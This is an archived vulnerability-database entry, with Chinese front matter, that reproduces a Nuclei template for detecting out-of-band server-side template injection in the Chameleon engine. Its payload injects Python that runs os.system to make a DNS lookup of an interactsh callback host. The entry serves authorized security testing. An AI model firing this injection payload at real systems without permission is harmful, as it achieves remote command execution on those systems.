---
title: 'chameleon-oob: Chameleon - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: chameleon-oob
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/chameleon-oob.yaml
biupoc_url: https://poc.biu.life/ti/x-gZ-YXfnWmgiHiGvb5s3Oh03fptfIy-wZera6_A5X2boD68CKmBybXtJ0l-fFt4d-CY8TwxGEDtZL06VhPHujiHeQsRLkJ4FVY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/chameleon-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://s4e.io/tools/chameleon-out-of-band-template-injection-ssti-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://chameleon.readthedocs.io/en/latest/
---

# chameleon-oob: Chameleon - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x-gZ-YXfnWmgiHiGvb5s3Oh03fptfIy-wZera6_A5X2boD68CKmBybXtJ0l-fFt4d-CY8TwxGEDtZL06VhPHujiHeQsRLkJ4FVY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chameleon-oob
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: chameleon-oob

info:
  name: Chameleon - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://chameleon.readthedocs.io/en/latest/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "<%3fpython+import+os%3f><%3fpython+os.system('nslookup+-type=SRV+{{interactsh-url}}')%3f>"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4b0a00483046022100a1a7d16120a0aed4f61ba57617da6c6ca6819d11af22d3f4a97d0ea6c55b3072022100c0d6fd6e33b1aaf824fa03be2a49de9d53c1a38e0c4d75cc3fea70ed686de139:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chameleon-oob-chameleon-out-of-band-template-injection.yaml`](../../pocs/2025/2025_chameleon-oob-chameleon-out-of-band-template-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/chameleon-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://s4e.io/tools/chameleon-out-of-band-template-injection-ssti-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://chameleon.readthedocs.io/en/latest/
